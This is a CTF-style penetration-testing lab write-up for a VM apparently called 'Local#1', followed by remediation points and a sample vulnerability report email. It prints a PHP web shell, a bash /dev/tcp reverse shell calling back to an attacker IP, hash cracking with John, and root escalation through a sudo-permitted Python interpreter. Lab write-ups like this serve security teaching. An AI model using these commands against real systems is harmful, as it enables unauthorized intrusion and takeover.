---

## Methodology

The assessment followed a structured penetration testing approach:

1. Reconnaissance
2. Enumeration
3. Initial Access
4. Privilege Escalation
5. Post-Exploitation

---

## Step 1 – IP Discovery

A network scan was performed using Nmap to identify active hosts on the network.

```bash
nmap -sn <network_range>

The target machine was identified based on its MAC address (VirtualBox vendor).

Step 2 – Port Scanning

A detailed scan was conducted:

nmap -sC -sV <target_ip>
Findings:
Port 21 (FTP) – Anonymous login enabled
Port 22 (SSH)
Port 80 (HTTP)
Step 3 – FTP Enumeration

Connected to FTP using anonymous login:

ftp <target_ip>

Discovered files:

life.c
template.html

Files were downloaded for analysis.

Step 4 – Web Enumeration

Directory brute-forcing identified a publicly accessible directory:

dirb http://<target_ip>
Key finding:
/files/ (directory listing enabled)
Step 5 – Initial Access (Web Shell)

A PHP web shell was created:

<?php echo shell_exec($_GET['cmd']); ?>

Uploaded via FTP and accessed through:

http://<target_ip>/files/shell.php?cmd=id

This provided remote command execution as:

www-data
Step 6 – Reverse Shell

A reverse shell was established using Netcat:

ncat -lvnp 4444

Triggered from browser:

bash -c 'bash -i >& /dev/tcp/<attacker_ip>/4444 0>&1'
http://10.10.160.73/files/shell2.php?cmd=bash%20-c%20%27bash%20-i%20%3E%26%20/dev/tcp/10.10.160.68/4444%200%3E%261%27

This provided interactive shell access.

Step 7 – Enumeration

Key findings:

Home directory:
ls -la /home

Discovered:

/home/important.txt
Step 8 – Credential Discovery

The file contained a reference to a script, which revealed:

shrek:061fe5e7b95d5f98208d7bc89ed2d569

The hash was identified as MD5.

Step 9 – Password Cracking

The hash was cracked using John the Ripper with a custom wordlist:

john --format=raw-md5 --wordlist=rockyou.txt --rules hash.txt

Recovered password:

youaresmart
Step 10 – User Access

Switched user:

su shrek
Step 11 – Privilege Escalation

Checked sudo permissions:

sudo -l
Finding:
(root) NOPASSWD: /usr/bin/python3.5
Step 12 – Root Access

Exploited Python privilege:

sudo /usr/bin/python3.5 -c 'import os; os.system("/bin/bash")'

Confirmed root access:

whoami

Output:

root
Step 13 – Flag Retrieval
cat /root/root.txt
Remediation

To prevent this attack, the following should be implemented:

Disable anonymous FTP access
Restrict directory listing on web servers
Prevent execution of uploaded files
Remove sensitive files from public directories
Enforce strong password policies
Avoid weak hashing algorithms like MD5
Restrict unnecessary sudo permissions
Vulnerability Report Email

Subject: Security Vulnerability Report: Privilege Escalation in Local#1

Dear Security Team,

I am writing to report a critical privilege escalation vulnerability identified during a security assessment.

Summary:

The system allows anonymous FTP access, enabling file uploads that can be executed via a publicly accessible web directory. This leads to remote command execution.

Impact:

An attacker can gain unauthorized access to the system, escalate privileges, and achieve full root control, compromising system integrity and confidentiality.

Proof of Access:

Root access was successfully obtained, and the flag located at /root/root.txt was retrieved.

Please let me know if further details are required.

Best regards,
[Ahmed Mohammed]

Ethical Considerations

All testing was conducted in a controlled lab environment with proper authorization. No real systems were targeted. The assessment followed ethical hacking principles, ensuring no harm was caused.